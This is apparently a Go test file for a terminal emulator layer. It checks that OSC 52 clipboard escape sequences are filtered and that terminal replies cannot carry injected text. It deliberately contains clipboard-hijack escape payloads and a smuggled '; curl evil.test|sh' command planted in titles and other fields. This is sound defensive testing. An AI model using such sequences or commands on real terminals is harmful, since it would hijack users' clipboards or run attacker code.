// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (c) 2025 Lem

package screen

import (
	"bytes"
	"crypto/sha256"
	"errors"
	"fmt"
	"os"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/lem-app/lem/internal/engine/resources/internal/vtparse"
)

// One pool for the tests that need no limits of their own: the module is
// compiled once.
var shared = NewPool(Limits{})

func newScreen(t testing.TB, cols, rows uint16) *Screen {
	t.Helper()
	s, err := shared.New(cols, rows)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(s.Close)
	return s
}

// An oscString is one OSC as the frame's xterm.js takes it: its number, -1
// when what stands there is none, and whether it ended so that its handler
// runs.
type oscString struct {
	num  int
	text string
	done bool
}

// reader is the test's own account of how the frame reads bytes: xterm.js's
// transition table, and its OSC parser's rule for the number. It shares the
// table with the package and nothing else.
type reader struct {
	st   vtparse.State
	dec  vtparse.Decoder
	in   bool
	body []rune
	oscs []oscString
}

func (r *reader) end(done bool) {
	text := string(r.body)
	num, rest, _ := strings.Cut(text, ";")
	n := -1
	if num != "" && len(num) <= 15 && strings.Trim(num, "0123456789") == "" {
		n, _ = strconv.Atoi(num)
	}
	r.oscs = append(r.oscs, oscString{n, rest, done})
	r.in = false
}

func (r *reader) feed(p []byte) {
	for i := 0; i < len(p); i++ {
		c, ok, again := r.dec.Byte(p[i])
		if again {
			i--
			continue
		}
		if !ok {
			continue
		}
		prev := r.st
		r.st = vtparse.Step(prev, c)
		if prev == vtparse.OSCString {
			if r.st == vtparse.OSCString && c != 0x9d {
				if c >= 0x20 {
					r.body = append(r.body, c)
				}
				continue
			}
			r.end(c == 0x07 || c == 0x1b || c == 0x9c)
		}
		if r.st == vtparse.OSCString {
			r.in, r.body = true, r.body[:0]
		}
	}
}

func (r *reader) ground() bool { return r.st == vtparse.Ground && !r.dec.Pending() }

// clipboard gives the clipboard strings among what the reader took, each as
// its text, with an unfinished one last.
func (r *reader) clipboard() []string {
	var out []string
	for _, o := range r.oscs {
		if o.num == 52 {
			out = append(out, o.text)
		}
	}
	if r.in {
		if num, _, _ := strings.Cut(string(r.body), ";"); strings.TrimLeft(num, "0") == "52" {
			out = append(out, "(unfinished) "+string(r.body))
		}
	}
	return out
}

// QUJD is "ABC".
var clipboardAttacks = []struct {
	name string
	in   string
	// The writes the frame would have made of it, had it arrived.
	writes int
	// The clipboard strings it holds, of any kind.
	strings int
}{
	{"write ended by BEL", "\x1b]52;c;QUJD\x07", 1, 1},
	{"write ended by ST", "\x1b]52;c;QUJD\x1b\\", 1, 1},
	{"write ended by the 8-bit ST", "\x1b]52;c;QUJD\u009c", 1, 1},
	{"write begun by the 8-bit OSC", "\u009d52;c;QUJD\x07", 1, 1},
	{"write begun and ended in 8 bits", "\u009d52;c;QUJD\u009c", 1, 1},
	{"write with no target", "\x1b]52;;QUJD\x07", 1, 1},
	{"write to the selection", "\x1b]52;s;QUJD\x07", 1, 1},
	{"write with zeros before the number", "\x1b]0052;c;QUJD\x07", 1, 1},
	{"write with a control character in the number", "\x1b]5\x002;c;QUJD\x07", 1, 1},
	// The frame reads 52 here; a string with such bytes in its number is taken
	// out without a write reported.
	{"write with a broken character in the number", "\x1b]5\xff2;c;QUJD\x07", 0, 1},
	{"write with a newline in the payload", "\x1b]52;c;QU\nJD\x07", 1, 1},
	{"write ended by an ESC that begins a sequence", "\x1b]52;c;QUJD\x1b[31m", 1, 1},
	{"query ended by BEL", "\x1b]52;c;?\x07", 0, 1},
	{"query ended by ST", "\x1b]52;c;?\x1b\\", 0, 1},
	{"query begun by the 8-bit OSC", "\u009d52;c;?\u009c", 0, 1},
	{"query with no target", "\x1b]52;;?\x07", 0, 1},
	{"string with no text", "\x1b]52\x07", 0, 1},
	{"write inside a device control string", "\x1bP1$q\x1b]52;c;QUJD\x07", 1, 1},
	{"write inside an application command", "\x1b_Gf=100;\x1b]52;c;QUJD\x07", 1, 1},
	{"write inside a privacy message", "\x1b^note\x1b]52;c;QUJD\x1b\\", 1, 1},
	{"write inside a title", "\x1b]0;a title\x1b]52;c;QUJD\x07", 1, 1},
	{"write inside a title, begun in 8 bits", "\x1b]0;a title\u009d52;c;QUJD\x07", 1, 1},
	{"write inside a hyperlink", "\x1b]8;;http://example.test/\x1b]52;c;QUJD\x07", 1, 1},
	{"write inside a control sequence", "\x1b[38;5\x1b]52;c;QUJD\x07", 1, 1},
	{"write after a lone ESC", "\x1b\x1b]52;c;QUJD\x07", 1, 1},
	{"write inside a clipboard string", "\x1b]52;c;QU\x1b]52;c;QUJD\x07", 1, 2},
	{"write inside a query", "\x1b]52;c;?\u009d52;c;QUJD\x07", 1, 2},
	{"two writes back to back", "\x1b]52;c;QUJD\x07\x1b]52;c;QUJD\x1b\\", 2, 2},
}

// The planted attack: each string, as a program would print it between two
// words, reaches the frame's parser as a clipboard string. The control: none
// does in what Write hands on, however the bytes are split across writes,
// and the words around it do.
func TestClipboardStringsAreNotHandedOn(t *testing.T) {
	for _, a := range clipboardAttacks {
		t.Run(a.name, func(t *testing.T) {
			in := []byte("before " + a.in + "after\r\n")
			var raw reader
			raw.feed(in)
			if got := raw.clipboard(); len(got) != a.strings {
				t.Fatalf("the attack is not one: the frame would take %d clipboard strings from %q, want %d", len(got), in, a.strings)
			}
			for cut := 0; cut <= len(in); cut++ {
				s := newScreen(t, 80, 24)
				var handed []byte
				out, _ := s.Write(in[:cut])
				handed = append(handed, out...)
				out, ground := s.Write(in[cut:])
				handed = append(handed, out...)
				var r reader
				r.feed(handed)
				if got := r.clipboard(); len(got) != 0 {
					t.Fatalf("split at %d: handed on %q, in which the frame finds the clipboard strings %q", cut, handed, got)
				}
				if !bytes.HasPrefix(handed, []byte("before ")) || !bytes.HasSuffix(handed, []byte("after\r\n")) {
					t.Fatalf("split at %d: handed on %q, without the text around the string", cut, handed)
				}
				if !r.ground() || ground != uint64(len(handed)) {
					t.Fatalf("split at %d: %q handed on, between sequences at %d", cut, handed, ground)
				}
				e := s.Effects()
				if len(e.Clipboard) != a.writes {
					t.Fatalf("split at %d: %d clipboard writes reported, want %d", cut, len(e.Clipboard), a.writes)
				}
				for _, c := range e.Clipboard {
					if string(c) != "ABC" {
						t.Fatalf("split at %d: a write of %q reported", cut, c)
					}
				}
				var snap reader
				snap.feed(s.Snapshot())
				if got := snap.clipboard(); len(got) != 0 {
					t.Fatalf("split at %d: the snapshot holds the clipboard strings %q", cut, got)
				}
				s.Close()
			}
		})
	}
}

// Every way to name what is written or asked for: each selection letter
// and cut buffer, alone and together, with a payload, a query, or nothing.
// The frame takes each as a clipboard string, whether or not it acts on it;
// none is handed on, live or in a snapshot.
func TestClipboardSelectionsAreNotHandedOn(t *testing.T) {
	targets := []string{"", "c", "p", "q", "s", "0", "1", "2", "3", "4", "5", "6", "7", "cp", "pc", "sc", "cs0", "pq", "c0p", "01234567", "cpqs01234567", "x", "C", "c;c"}
	payloads := []string{"QUJD", "?", "", "QUJ", "!"}
	ends := []string{"\x07", "\x1b\\", "\u009c"}
	begins := []string{"\x1b]", "\u009d"}
	n := 0
	for _, target := range targets {
		for _, payload := range payloads {
			for _, begin := range begins {
				for _, end := range ends {
					in := []byte("before\r\n" + begin + "52;" + target + ";" + payload + end + "after\r\n")
					var raw reader
					raw.feed(in)
					if len(raw.clipboard()) != 1 {
						t.Fatalf("%q is no clipboard string to the frame", in)
					}
					// Whole, and split inside the string at every place.
					s := newScreen(t, 80, 24)
					for cut := len("before\r\n"); cut < len(in)-len("after\r\n"); cut++ {
						out, _ := s.Write(in[:cut])
						handed := slices.Clone(out)
						out, _ = s.Write(in[cut:])
						handed = append(handed, out...)
						var r, snap reader
						r.feed(handed)
						snap.feed(s.Snapshot())
						if len(r.clipboard()) != 0 || len(snap.clipboard()) != 0 {
							t.Fatalf("%q split at %d: handed on %q, snapshot holds %q", in, cut, handed, snap.clipboard())
						}
						if e := s.Effects(); len(e.Reply) != 0 {
							t.Fatalf("%q: answered %q", in, e.Reply)
						}
						n++
					}
					s.Close()
				}
			}
		}
	}
	t.Logf("%d strings and splits", n)
}

// A query for the clipboard gets no answer: nothing comes back for the
// program, and nothing is reported as a write. The same output's other
// questions are answered, so the silence is about the clipboard.
func TestClipboardQueryIsNotAnswered(t *testing.T) {
	for _, a := range clipboardAttacks {
		if a.writes != 0 {
			continue
		}
		t.Run(a.name, func(t *testing.T) {
			s := newScreen(t, 80, 24)
			out, _ := s.Write([]byte("\x1b[5n" + a.in + "\x1b[6n"))
			e := s.Effects()
			if string(e.Reply) != "\x1b[0n\x1b[1;1R" {
				t.Errorf("the answers were %q, want those to the two status reports alone", e.Reply)
			}
			if len(e.Clipboard) != 0 {
				t.Errorf("a query was reported as the write %q", e.Clipboard)
			}
			var r reader
			r.feed(out)
			if got := r.clipboard(); len(got) != 0 {
				t.Errorf("the query was handed on: %q", out)
			}
		})
	}
}

// What a write reports is held to the frame's own rules for one.
func TestClipboardWriteRules(t *testing.T) {
	big := strings.Repeat("QUJD", 100*1024/3+1)
	for _, c := range []struct {
		in   string
		want []string
	}{
		{"\x1b]52;c;aGVsbG8=\x07", []string{"hello"}},
		{"\x1b]52;pc;aGVsbG8=\x07", []string{"hello"}},
		{"\x1b]52;p;aGVsbG8=\x07", nil},             // the primary selection alone
		{"\x1b]52;x;aGVsbG8=\x07", nil},             // no target there is
		{"\x1b]52;c;aGVsbG8\x07", nil},              // not whole base64
		{"\x1b]52;c;/w==\x07", nil},                 // not UTF-8
		{"\x1b]52;c;\x07", nil},                     // nothing
		{"\x1b]52;c;aGVsbG8=\x18", nil},             // cancelled
		{"\x1b]52;c;" + big + "\x07", []string{""}}, // more than the frame takes: said, not copied
		{"\x1b]000000052;c;aGVsbG8=\x07", nil},      // no number a program writes
	} {
		s := newScreen(t, 80, 24)
		out, _ := s.Write([]byte(c.in))
		var got []string
		for _, b := range s.Effects().Clipboard {
			got = append(got, string(b))
		}
		if !slices.Equal(got, c.want) {
			t.Errorf("%.40q: reported %q, want %q", c.in, got, c.want)
		}
		var r reader
		r.feed(out)
		if len(r.clipboard()) != 0 || len(out) > 2 {
			t.Errorf("%.40q: handed on %.60q", c.in, out)
		}
		s.Close()
	}
}

// Everything else is handed on byte for byte, whatever it is and however it
// is split.
func TestOtherOutputIsHandedOnUnchanged(t *testing.T) {
	for _, in := range []string{
		"plain text\r\n",
		"\x1b[1;31mred\x1b[0m \x1b]0;title\x07 \x1b]8;;http://example.test/\x1b\\link\x1b]8;;\x1b\\",
		"\x1b]7501;state=working\x1b\\ \x1b]5;x\x07 \x1b]520;x\x07 \x1b]152;c;QUJD\x07 \x1b]5a2;c;QUJD\x07",
		"\x1bP1$qm\x1b\\ \x1b_Gf=100;AAAA\x1b\\ \x1b^pm\x1b\\ \x1bXsos\x1b\\",
		"你好 🎉 é \u009b31mred\u009b0m \u0085 \u009d0;title\u009c",
		"\xff\xfe broken \xc3 \xe4\xbd character \x80",
		"\x1b]\x00\x01\x02\x03 0;held\x07 \x1b]\x07 \x1b];\x07",
		"\x1b7\x1b[s\x1b[?1049h\x1b[?1049l\x1b8\x1b[u\x1b[!p\x1b[4 q\x1bc",
	} {
		for cut := 0; cut <= len(in); cut++ {
			s := newScreen(t, 80, 24)
			out, _ := s.Write([]byte(in[:cut]))
			got := string(out)
			out, _ = s.Write([]byte(in[cut:]))
			got += string(out)
			// Bytes of a character that never ended are still held.
			out, _ = s.Write([]byte("\r\n"))
			got += string(out)
			if got != in+"\r\n" {
				t.Fatalf("split at %d: %q was handed on as %q", cut, in, got)
			}
			if n := s.Faults(); n != 0 {
				t.Fatalf("%q: the library failed", in)
			}
			s.Close()
		}
	}
}

// A string whose number never comes is not waited for without end.
func TestHeldBytesAreBounded(t *testing.T) {
	s := newScreen(t, 80, 24)
	total := 0
	out, _ := s.Write([]byte("\x1b]"))
	total += len(out)
	for i := 0; i < 1000; i++ {
		out, _ = s.Write(bytes.Repeat([]byte{0}, 1024))
		total += len(out)
	}
	if n := len(s.st.osc.held); n > heldMax+4 {
		t.Fatalf("%d bytes held back", n)
	}
	out, _ = s.Write([]byte("\x07after"))
	if !bytes.HasSuffix(out, []byte("after")) {
		t.Fatalf("handed on %q after the string", out)
	}
}

// A snapshot is taken at the offset Write reports, and that offset is
// between sequences and characters for the frame: at every prefix of every
// input here, the bytes handed on up to it leave the frame's parser between
// sequences, and so does the snapshot itself.
func TestOffsetAndSnapshotAreBetweenSequences(t *testing.T) {
	inputs := []string{
		"text \x1b[1;38;2;10;20;30mcolour\x1b[0m \x1b]0;a title\x1b\\ \x1b]8;;http://example.test/\x1b\\link\x1b]8;;\x1b\\\r\n",
		"\x1bP1$qm\x1b\\ \x1b_Gf=100;AAAA\x1b\\ 你好 🎉 é \u009b31mred\u009b0m \x1b(0lqk\x1b(B\r\n",
		"\x1b[?1049h\x1b[2J\x1b[5;5Hfull screen\x1b7\x1b[?25l\x1b[?1049l\x1b8\x1b]52;c;QUJD\x07back\r\n",
		"\x1b]7501;state=working\x1b\\\x1b[4 q\x1b[?7l\x1b[5;20r\x1b[?6h\x1b[3;3Hx\x1b[!p\x1bc after a reset",
	}
	for _, in := range inputs {
		s := newScreen(t, 40, 10)
		var handed []byte
		for i := 0; i < len(in); i++ {
			out, ground := s.Write([]byte{in[i]})
			handed = append(handed, out...)
			if ground > uint64(len(handed)) {
				t.Fatalf("%q: offset %d past the %d bytes handed on", in[:i+1], ground, len(handed))
			}
			var r reader
			r.feed(handed[:ground])
			if !r.ground() {
				t.Fatalf("%q: the offset %d is inside a sequence: %q", in[:i+1], ground, handed[:ground])
			}
			var sr reader
			snap := s.Snapshot()
			sr.feed(snap)
			if !sr.ground() {
				t.Fatalf("%q: the snapshot ends inside a sequence: %q", in[:i+1], snap)
			}
		}
		if n := s.Faults(); n != 0 {
			t.Fatalf("%q: the library failed", in)
		}
	}
}

// The snapshot's last gate, with the attack planted where only it can stop
// it: a title that carries a clipboard string and ends inside a sequence, as
// if the library had kept one and the composer had let it through.
func TestSnapshotGate(t *testing.T) {
	s := newScreen(t, 80, 24)
	s.Write([]byte("text\r\n"))
	s.mu.Lock()
	s.title = "x\x07\x1b]52;c;QUJD\x07\x1b]52;c;?\x1b\\\u009d52;c;QUJD\u009c"
	s.st.status = "state=working\x07\x1b]52;c;QUJD"
	s.mu.Unlock()
	snap := s.Snapshot()
	var r reader
	r.feed(snap)
	if got := r.clipboard(); len(got) != 0 {
		t.Errorf("the snapshot holds the clipboard strings %q", got)
	}
	if !bytes.Contains(snap, []byte("text")) {
		t.Errorf("the snapshot lost the screen: %q", snap)
	}

	s.mu.Lock()
	s.title, s.st.status = "", ""
	s.st.cursorStyle = 4
	s.mu.Unlock()
	for _, tail := range []string{"\x1b", "\x1b[3", "\x1b]0;open", "\x1bPopen", "\xe4\xbd"} {
		got := sieve(append(s.Snapshot(), tail...))
		var r reader
		r.feed(got)
		if !r.ground() {
			t.Errorf("a snapshot ending in %q is handed out ending inside a sequence", tail)
		}
	}
}

// A module with any other checksum is refused before it is compiled. This
// one is the pinned module with a custom section added, which changes
// nothing it does: it would compile and run.
func TestOtherModuleIsRefused(t *testing.T) {
	other := append(slices.Clone(vtWasm), 0x00, 0x05, 0x03, 'l', 'e', 'm', 0x00)
	if sha256.Sum256(other) == sha256.Sum256(vtWasm) {
		t.Fatal("the other module is the same")
	}
	p := newPool(Limits{}, other)
	defer p.Close()
	s, err := p.New(80, 24)
	if !errors.Is(err, ErrModule) {
		if s != nil {
			s.Write([]byte("it runs"))
		}
		t.Fatalf("a module with another checksum: %v, want %v", err, ErrModule)
	}
	// And the pinned one is what the file is.
	if err := checkModule(vtWasm); err != nil {
		t.Fatal(err)
	}
}

func TestReplies(t *testing.T) {
	s := newScreen(t, 80, 24)
	s.Write([]byte("\x1b[c"))
	e := s.Effects()
	if !regexp.MustCompile(`^\x1b\[\?[0-9;]+c$`).Match(e.Reply) {
		t.Errorf("device attributes answered %q", e.Reply)
	}
	// 52 among the attributes would tell the program the clipboard can be
	// read and written.
	if slices.Contains(strings.Split(strings.Trim(string(e.Reply), "\x1b[?c"), ";"), "52") {
		t.Errorf("the device attributes %q name the clipboard", e.Reply)
	}
	s.Write([]byte("ab\x1b[6n\x1b[>q"))
	e = s.Effects()
	if !bytes.HasPrefix(e.Reply, []byte("\x1b[1;3R")) {
		t.Errorf("cursor position answered %q", e.Reply)
	}
	if e = s.Effects(); e.Reply != nil || e.Title != nil || e.Status != nil || e.Clipboard != nil {
		t.Errorf("effects reported twice: %+v", e)
	}
}

func TestTitleAndStatus(t *testing.T) {
	s := newScreen(t, 80, 24)
	step := func(in string, title, status *string) {
		t.Helper()
		s.Write([]byte(in))
		e := s.Effects()
		show := func(p *string) string {
			if p == nil {
				return "(none)"
			}
			return strconv.Quote(*p)
		}
		if show(e.Title) != show(title) || show(e.Status) != show(status) {
			t.Errorf("%q: title %s, status %s; want %s and %s", in, show(e.Title), show(e.Status), show(title), show(status))
		}
	}
	str := func(s string) *string { return &s }
	step("\x1b]0;one\x07", str("one"), nil)
	step("\x1b]2;one\x1b\\", nil, nil)
	step("\x1b]2;two\x1b\\", str("two"), nil)
	step("\x1b]7501;state=working:msg=aGk=\x1b\\", nil, str("working"))
	step("\x1b]7501;state=working\x1b\\", nil, nil)
	step("\x1b]7501;id=job:state=error\x1b\\", nil, nil) // a job's record
	step("\x1b]7501;?\x1b\\", nil, nil)                  // a query
	step("\x1b]7501;state=bogus\x1b\\", nil, nil)
	step("\x1b]7501;state=blocked\x07", nil, str("blocked"))
	if snap := s.Snapshot(); !bytes.HasPrefix(snap, []byte("\x1b]2;two\x1b\\\x1b]7501;state=blocked\x1b\\")) {
		t.Errorf("the snapshot begins %.80q", snap)
	}
	step("\x1b]7501;state=clear\x07", nil, str(""))
	step("\x1b]7501;state=done\x07", nil, str("done"))
	// A full reset ends the status, as the frame does, and leaves the
	// title, as xterm.js does.
	step("\x1bc", nil, str(""))
	if snap := s.Snapshot(); bytes.Contains(snap, []byte("7501")) || !bytes.HasPrefix(snap, []byte("\x1b]2;two\x1b\\")) {
		t.Errorf("after a reset the snapshot has a status, or not the title: %.80q", snap)
	}
}

// The package's copies of the frame's figures are the frame's.
func TestFrameFigures(t *testing.T) {
	b, err := os.ReadFile("../../../control/web/term.js")
	if err != nil {
		t.Fatal(err)
	}
	src := string(b)
	for _, line := range []string{
		fmt.Sprintf("scrollback: %d,", frameScrollback),
		fmt.Sprintf("const STATUS_CAPS = Object.freeze({ report: %d, key: %d, msg: %d, title: %d, app: %d, id: %d });",
			statusMax, statusKeyMax, statusCaps["msg"], statusCaps["title"], statusCaps["app"], statusCaps["id"]),
		"export const PROGRAM_STATES = Object.freeze(['" + strings.Join(statusStates, "', '") + "']);",
		"maxBytes: 100 * 1024,",
		"if (!/^[cpqs0-7]*$/.test(targets) || !(targets === '' || /[cs0]/.test(targets))) return { kind: 'invalid' };",
		"const m = /^([a-z]+)=([A-Za-z0-9_.,+/=-]*)$/.exec(pair);",
	} {
		if !strings.Contains(src, line) {
			t.Errorf("term.js no longer has: %s", line)
		}
	}
}

// A snapshot is not cut after a character that the next code point may
// still join: the offset stays before it until something shows the
// character is whole, and the character waits with it.
func TestOffsetWaitsForAWholeCharacter(t *testing.T) {
	for _, c := range []struct {
		in     string
		behind int // bytes handed on after the offset
	}{
		{"ab", 1},                      // a mark could still join the b
		{"ab\r", 0},                    // a control: xterm.js forgets the character before
		{"ab\x1b[0m", 0},               // and so does a sequence
		{"e\u0301", 3},                 // more marks may follow
		{"\U0001F468\u200d", 7},        // a joined emoji, half sent
		{"你好", 6},                      // no place between these is known whole
		{"你好a", 7},                     // nor before an ASCII character after them
		{"你好ab", 1},                    // between two ASCII characters is
		{"a\x1b[38;5;300", 11},         // inside a sequence
		{"ab\x1b]0;t\x07", 0},          // a string's end
		{"ab\u009d52;c;QUJD\u009c", 1}, // a string taken out whole leaves the reader where it was
	} {
		s := newScreen(t, 80, 24)
		out, ground := s.Write([]byte(c.in))
		if got := len(out) - int(ground); got != c.behind {
			t.Errorf("%q: the offset is %d bytes behind what was handed on, want %d", c.in, got, c.behind)
		}
		s.Close()
	}
}

// An answer is typed at the program's terminal, so none may carry text the
// program chose. The planted attack: a command and a line end are put
// wherever a terminal keeps a program's text (the titles, the directory,
// colours, a link, the status record, the answerback), and then everything
// that asks a terminal to report something is sent.
func TestRepliesCarryNoProgramText(t *testing.T) {
	const cmd = "; curl evil.test|sh\n"
	plant := "\x1b]0;" + cmd + "\x07\x1b]1;" + cmd + "\x07\x1b]2;" + cmd + "\x1b\\" +
		"\x1b]7;file://host/tmp/" + cmd + "\x07\x1b]8;;http://example.test/" + cmd + "\x07x\x1b]8;;\x07" +
		"\x1b]10;" + cmd + "\x07\x1b]11;" + cmd + "\x07\x1b]4;1;" + cmd + "\x07\x1b]12;" + cmd + "\x07" +
		"\x1b]7501;state=working:msg=" + cmd + "\x07\x1b]7501;state=working:msg=Y3VybA==\x07" +
		"\x1b]9;" + cmd + "\x07\x1b]777;notify;" + cmd + ";" + cmd + "\x07\x1b]1337;CurrentDir=" + cmd + "\x07" +
		"\x1b]11;#102030\x07\x1b]4;1;rgb:aa/bb/cc\x07\x1b[1;38;2;1;2;3m\x1b[2;10r\x1b[3 q\x1b]22;" + cmd + "\x07"
	queries := []string{
		"\x1b[c", "\x1b[>c", "\x1b[=c", "\x1b[5n", "\x1b[6n", "\x1b[?6n", "\x1b[?15n", "\x1b[?996n", "\x1b[>q", "\x1b[>0q",
		"\x1b[21t", "\x1b[20t", "\x1b[18t", "\x1b[14t", "\x1b[16t", "\x1b[19t", "\x1b[11t", "\x1b[13t",
		"\x1b]0;?\x07", "\x1b]2;?\x07", "\x1b]7;?\x07", "\x1b]7501;?\x07", "\x1b]8;?\x07", "\x1b]22;?\x07",
		"\x1b]4;1;?\x07", "\x1b]10;?\x07", "\x1b]11;?\x1b\\", "\x1b]12;?\x07", "\x1b]104\x07", "\x1b]52;c;?\x07", "\x1b]5522;type=read;?\x07",
		"\x1bP$qm\x1b\\", "\x1bP$qr\x1b\\", "\x1bP$q q\x1b\\", "\x1bP$q\"p\x1b\\", "\x1bP$q" + cmd + "\x1b\\",
		"\x1bP+q544e\x1b\\", "\x1bP+q" + fmt.Sprintf("%x", cmd) + "\x1b\\", "\x1b[?2004$p", "\x1b[4$p", "\x1b[?u", "\x1b[?2048$p",
		"\x05", "\x1bZ", "\x1b[x", "\x1b[1x", "\x1b[?1;2;3S", "\x1b[1;1;1;1;1*y", "\x1b_Gi=1,a=q;AAAA\x1b\\", "\x1b[?996n", "\x1b[0c",
	}
	s := newScreen(t, 80, 24)
	s.Write([]byte(plant))
	if r := s.Effects().Reply; len(r) != 0 {
		t.Errorf("the settings alone were answered: %q", r)
	}
	// Each answer is of one of these forms and no other: a control
	// sequence of numbers; a setting's value in numbers; the terminal's
	// name and version; a colour in hex digits.
	form := regexp.MustCompile(`^(\x1b\[[<=>?]?[0-9;:]*[ $]?[a-zA-Z]|\x1bP[01]\$r[0-9;:]*[ "]?[a-z]?\x1b\\|\x1b\][0-9;]+;rgb:[0-9a-f/]+(\x07|\x1b\\))+$`)
	answered := 0
	for _, q := range queries {
		s.Write([]byte(q))
		r := s.Effects().Reply
		t.Logf("%-28q %q", q, r)
		if len(r) == 0 {
			continue
		}
		answered++
		// The answer to OSC 7501's query is fixed text, and only exactly it.
		rest := bytes.ReplaceAll(r, []byte(statusAnswer), nil)
		if len(rest) > 0 && !form.Match(rest) || bytes.ContainsAny(r, "\r\n") || bytes.Contains(r, []byte("curl")) || bytes.Contains(r, []byte("6375726c")) {
			t.Errorf("%q was answered %q", q, r)
		}
	}
	if answered < 8 {
		t.Errorf("only %d queries were answered: the test asks too little", answered)
	}

	// The same at the gate itself: answers the library can give, and
	// forged ones, that carry text.
	for _, r := range []string{
		"\x1b]l" + cmd + "\x1b\\", "\x1b]L" + cmd + "\x1b\\", "\x1b]7;file://host/tmp/x\x1b\\", "\x1b]7501;state=working\x1b\\",
		"\x1bP1+r544e=787465726d\x1b\\", "\x1bP1$r" + cmd + "\x1b\\", "\x1b]11;" + cmd + "\x07", "\x1b[1;1R\n", "ls\n", "\x1b[1;1R; ls",
		"\x1bP>|x\ny\x1b\\", "\x1b]52;c;QUJD\x07", "answerback",
	} {
		if fixedReply.MatchString(r) {
			t.Errorf("an answer of %q would be typed at the program", r)
		}
	}
}

// xterm.js keeps the title it has over a full reset, until the program sets
// another; the library empties its own. The title reported and the one in a
// snapshot are the frame's.
func TestTitleIsKeptOverAFullReset(t *testing.T) {
	s := newScreen(t, 80, 24)
	s.Write([]byte("\x1b]2;a title\x07text\r\n"))
	if e := s.Effects(); e.Title == nil || *e.Title != "a title" {
		t.Fatalf("the title reported: %v", e.Title)
	}
	s.Write([]byte("\x1bcafter the reset\r\n"))
	if e := s.Effects(); e.Title != nil {
		t.Errorf("a full reset is reported as the title %q", *e.Title)
	}
	if snap := s.Snapshot(); !bytes.HasPrefix(snap, []byte("\x1b]2;a title\x1b\\")) {
		t.Errorf("the snapshot after a full reset begins %q", snap[:min(len(snap), 40)])
	}
	s.Write([]byte("\x1b]2;\x07"))
	if e := s.Effects(); e.Title == nil || *e.Title != "" {
		t.Errorf("a title emptied after the reset is reported as %v", e.Title)
	}
	s.Write([]byte("\x1b]2;another\x07\x1bc\x1b]2;another\x07"))
	if e := s.Effects(); e.Title == nil || *e.Title != "another" || !bytes.Contains(s.Snapshot(), []byte("\x1b]2;another\x1b\\")) {
		t.Errorf("a title set around a reset is reported as %v", e.Title)
	}
}

// The library has one scroll region and xterm.js one a screen: the
// library's is the showing screen's, whichever way the program switched.
func TestRegionFollowsTheScreen(t *testing.T) {
	region := func(s *Screen) string {
		s.mu.Lock()
		defer s.mu.Unlock()
		return string(s.t.state(0, extraRegion, nil))
	}
	for _, enter := range []string{"\x1b[?1049h", "\x1b[?47h", "\x1b[?1047h", "\u009b?1049h", "\x1b[?1;1049h"} {
		leave := strings.Replace(enter, "h", "l", 1)
		s := newScreen(t, 80, 24)
		s.Write([]byte("\x1b[5;10r\x1b[7;3Htext"))
		primary := region(s)
		if primary == "" {
			t.Fatal("a region is written as nothing")
		}
		s.Write([]byte(enter + "\x1b[6n"))
		if got := region(s); got != "" {
			t.Errorf("%q: the alternate screen has the region %q", enter, got)
		}
		if got := string(s.Effects().Reply); enter != "\x1b[?1;1049h" && got != "\x1b[7;7R" {
			t.Errorf("%q: the cursor is at %q after the switch", enter, got)
		}
		s.Write([]byte("\x1b[12;20r\x1b[15;9H"))
		alternate := region(s)
		s.Write([]byte(leave))
		if got := region(s); got != primary || alternate == primary {
			t.Errorf("%q: back on the primary screen the region is %q, it was %q (the alternate screen's: %q)", enter, got, primary, alternate)
		}
		s.Write([]byte(enter))
		if got := region(s); got != "" {
			t.Errorf("%q: entered again, the alternate screen has the region %q", enter, got)
		}
		s.Write([]byte(leave + "\x1b[r" + enter + "\x1b[2;4r" + leave))
		if got := region(s); got != "" {
			t.Errorf("%q: the alternate screen's region became the primary screen's: %q", enter, got)
		}
		if n := s.Faults(); n != 0 {
			t.Errorf("%q: the library failed %d times", enter, n)
		}
		s.Close()
	}
}

// The screen alone is the whole snapshot's screen without its scrollback: drawn into a new
// terminal, it shows what the whole one shows, with nothing above it. Under a full-screen
// program's, the primary screen is there for when it leaves.
func TestScreenAloneIsTheScreenWithoutItsScrollback(t *testing.T) {
	for _, alt := range []bool{false, true} {
		s := newScreen(t, 40, 6)
		var in bytes.Buffer
		for i := range 30 {
			fmt.Fprintf(&in, "\x1b[3%dmline %02d\x1b[0m %s\r\n", i%8, i, strings.Repeat("w", i))
		}
		in.WriteString("\x1b[?2004h\x1b[2;5rlast\x1b[3;7H")
		if alt {
			in.WriteString("\x1b[?1049h\x1b[Hfull screen\r\n\x1b[1mbold\x1b[4;2H")
		}
		s.Write(in.Bytes())
		only, whole := s.ComposedScreen(), s.Snapshot()
		if bytes.Contains(only, []byte("line 05")) || !bytes.Contains(whole, []byte("line 05")) {
			t.Fatalf("alt %v: the screen alone has the scrollback, or the whole has none: %q", alt, only)
		}
		a, b := newScreen(t, 40, 6), newScreen(t, 40, 6)
		a.Write(whole)
		b.Write(only)
		// The four character sets as a new terminal has them, said or not: the same.
		plain := func(b []byte) []byte { return bytes.TrimSuffix(b, []byte("\x1b(B\x1b)B\x1b*B\x1b+B")) }
		if got, want := plain(b.ComposedScreen()), plain(a.ComposedScreen()); !bytes.Equal(got, want) {
			t.Errorf("alt %v: drawn, the screen alone is\n%q\nthe whole snapshot's screen\n%q", alt, got, want)
		}
		b.mu.Lock()
		n := b.t.scrollbackRows()
		b.mu.Unlock()
		if n != 0 {
			t.Errorf("alt %v: the screen alone, drawn, left %d rows of scrollback", alt, n)
		}
		if alt {
			// The full-screen program leaves: the primary screen under it is there.
			a.Write([]byte("\x1b[?1049l"))
			b.Write([]byte("\x1b[?1049l"))
			if got, want := plain(b.ComposedScreen()), plain(a.ComposedScreen()); !bytes.Equal(got, want) {
				t.Errorf("after the full-screen program, the screen alone's primary screen is\n%q\nthe whole's\n%q", got, want)
			}
		}
	}
}
